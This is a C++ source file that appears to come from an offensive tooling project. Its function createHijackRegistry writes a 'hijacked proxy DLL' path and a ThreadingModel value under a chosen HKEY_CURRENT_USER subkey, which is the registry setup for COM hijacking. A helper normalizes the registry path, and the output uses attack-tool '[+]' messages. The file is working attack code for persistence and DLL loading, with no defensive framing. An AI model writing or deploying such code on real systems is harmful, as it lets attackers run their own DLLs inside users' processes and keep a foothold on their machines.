#include "registry.h"

#include "candidate.h"

#include <windows.h>

#include <algorithm>
#include <iostream>
#include <stdexcept>

namespace pipeline {

/* this function removes extra spaces, converts / into \, and removes prefixes such as HKCU\ or HKEY_CURRENT_USER\
*/
std::wstring normalizeRegistrySubkey(std::wstring path) {
    path = trimW(path);
    std::replace(path.begin(), path.end(), L'/', L'\\');

    static const wchar_t* prefixes[] = {
        L"HKCU\\", L"HKCU:", L"hkcu\\", L"hkcu:",
        L"HKEY_CURRENT_USER\\", L"HKEY_CURRENT_USER:"
    };
    for (const wchar_t* prefix : prefixes) {
        const std::size_t prefixLen = wcslen(prefix);
        if (path.size() >= prefixLen &&
            _wcsnicmp(path.c_str(), prefix, prefixLen) == 0) {
            path.erase(0, prefixLen);
            break;
        }
    }
    return path;
}

// this function creates the registry entries for the hijacked proxy DLL
void createHijackRegistry(const std::wstring& hkcuPath,
                          const std::wstring& proxyDllPath,
                          const bool verbose) {
    const std::wstring subkey = normalizeRegistrySubkey(hkcuPath);
    if (subkey.empty()) {
        throw std::runtime_error("Registry subkey is empty after normalization.");
    }

    HKEY hKey = nullptr;
    LONG result = RegCreateKeyExW(
        HKEY_CURRENT_USER,
        subkey.c_str(),
        0,
        nullptr,
        REG_OPTION_NON_VOLATILE,
        KEY_SET_VALUE | KEY_CREATE_SUB_KEY,
        nullptr,
        &hKey,
        nullptr);

    if (result != ERROR_SUCCESS) {
        throw std::runtime_error("RegCreateKeyExW failed. Error: " + std::to_string(result));
    }

    result = RegSetValueExW(
        hKey,
        nullptr,
        0,
        REG_SZ,
        reinterpret_cast<const BYTE*>(proxyDllPath.c_str()),
        static_cast<DWORD>((proxyDllPath.size() + 1) * sizeof(wchar_t)));

    if (result != ERROR_SUCCESS) {
        RegCloseKey(hKey);
        throw std::runtime_error("Failed to set default DLL path. Error: " + std::to_string(result));
    }

    const wchar_t* threadingModel = L"Both";
    result = RegSetValueExW(
        hKey,
        L"ThreadingModel",
        0,
        REG_SZ,
        reinterpret_cast<const BYTE*>(threadingModel),
        static_cast<DWORD>((wcslen(threadingModel) + 1) * sizeof(wchar_t)));

    if (result != ERROR_SUCCESS) {
        RegCloseKey(hKey);
        throw std::runtime_error("Failed to set ThreadingModel. Error: " + std::to_string(result));
    }

    RegCloseKey(hKey);

    if (!verbose) return;

    std::wcout << L"[+] Registry entries created successfully.\n";
    std::wcout << L"    Subkey (relative) : " << subkey << L'\n';
    std::wcout << L"    Default value     : " << proxyDllPath << L'\n';
    std::wcout << L"    ThreadingModel    : Both\n";
}

} // namespace pipeline
